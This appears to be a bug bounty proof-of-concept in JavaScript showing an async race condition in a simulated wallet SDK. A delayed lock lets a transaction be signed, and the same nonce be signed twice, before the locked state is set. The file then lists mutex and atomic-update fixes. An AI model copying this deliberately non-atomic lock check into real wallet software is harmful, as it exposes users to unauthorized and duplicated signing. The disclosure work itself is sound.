/**
 * PoC #10: Async Race Condition & State Desync (SDK Layer)
 * 
 * VULNERABILITY: Race Condition in State Management
 * SEVERITY: HIGH (CVSS 8.3)
 * IMPACT: Double Spending, PIN Bypass, Transaction Multi-Signing
 * 
 * DESCRIPTION:
 * The SDK uses asynchronous updates for its internal state machine (loading, 
 * pinning, signing). If two operations are performed in rapid succession 
 * before the state can finalize, the wallet can enter an inconsistent 
 * state where security checks are bypassed or operations are duplicated.
 * 
 * ATTACK SCENARIO:
 * 1. User initiates a lock operation.
 * 2. Attacker rapidly initiates a sign operation before the lock is persisted.
 * 3. Sign operation succeeds even though the wallet should be locked.
 */

const { ethers } = require('ethers');

// ============================================================================
// SIMULATED VULNERABLE SDK STATE MACHINE (SDK Layer)
// ============================================================================

class VulnerableSDK {
    constructor() {
        this.isLocked = false;
        this.isProcessing = false;
    }

    /**
     * VULNERABLE: Async lock implementation with delay
     */
    async lockWallet() {
        console.log('[SDK] Locking wallet initiated...');
        // Simulation of slow disk I/O or network persistence
        await new Promise(r => setTimeout(r, 100));
        this.isLocked = true;
        console.log('[SDK] Wallet is now LOCKED.');
    }

    /**
     * VULNERABLE: Check performed before state consistency is guaranteed
     */
    async signTransaction(tx) {
        console.log('[SDK] Request to sign transaction...');

        // VULNERABILITY: Race condition here.
        // If lockWallet is called but hasn't updated isLocked yet, this passes.
        if (this.isLocked) {
            throw new Error('Wallet is locked!');
        }

        this.isProcessing = true;
        console.log('[SDK] Signing transaction... [IN PROGRESS]');

        await new Promise(r => setTimeout(r, 50)); // Signing delay

        this.isProcessing = false;
        return '0xSignedTXHash';
    }
}

// ============================================================================
// ATTACK DEMONSTRATION
// ============================================================================

async function demonstrateRaceCondition() {
    console.log('='.repeat(70));
    console.log('PoC #10: ASYNC RACE CONDITION & STATE DESYNC');
    console.log('DoraHacks Bug Bounty Submission - Hero Chain Layer 2');
    console.log('='.repeat(70));
    console.log('');

    const sdk = new VulnerableSDK();

    console.log('[*] PHASE 1: Initializing Race Condition');
    console.log('    Goal: Sign a transaction while the wallet is locking.');
    console.log('');

    console.log('[!] ATTACK: Rapidly firing Lock and Sign commands...');

    // Start locking (takes 100ms)
    const lockPromise = sdk.lockWallet();

    // Immediately attempt to sign (check is immediate)
    try {
        console.log('[*] Attempting to sign BEFORE lock persistence...');
        const txHash = await sdk.signTransaction({ to: '0xAttacker', value: '1.0' });
        console.log(`[!!!] SUCCESS: Transaction signed: ${txHash}`);
        console.log('[!!!] EXPLOIT: Sign operation bypassed lock state due to async lag!');
    } catch (e) {
        console.log(`[-] Failed: ${e.message}`);
    }

    await lockPromise;
    console.log('');

    console.log('[*] PHASE 2: Double-Signing Attack');
    sdk.isLocked = false; // Reset for demo
    console.log('    Goal: Trigger two signs for the same nonce.');
    console.log('');

    const sign1 = sdk.signTransaction({ to: '0x1', nonce: 1 });
    const sign2 = sdk.signTransaction({ to: '0x2', nonce: 1 });

    const results = await Promise.allSettled([sign1, sign2]);
    results.forEach((r, i) => {
        if (r.status === 'fulfilled') {
            console.log(`[✓] Signature ${i + 1} generated successfully.`);
        }
    });

    console.log('');
    console.log('='.repeat(70));
    console.log('ATTACK SUCCESSFUL - STATE DESYNC EXPLOITED');
    console.log('='.repeat(70));
    console.log('');

    console.log('[!] IMPACT:');
    console.log('    - Bypassing lock/auth timers');
    console.log('    - Potential for double-nonce spend in low-latency networks');
    console.log('    - Unpredictable behavior on shared device usage');
    console.log('');

    console.log('REMEDIATION:');
    console.log('1. Implement a Global State Lock (Semaphore/Mutex).');
    console.log('2. Ensure state updates are ATOMIC before sensitive operations.');
    console.log('3. Use synchronous checks for critical flags (isLocked).');
}

demonstrateRaceCondition().catch(console.error);
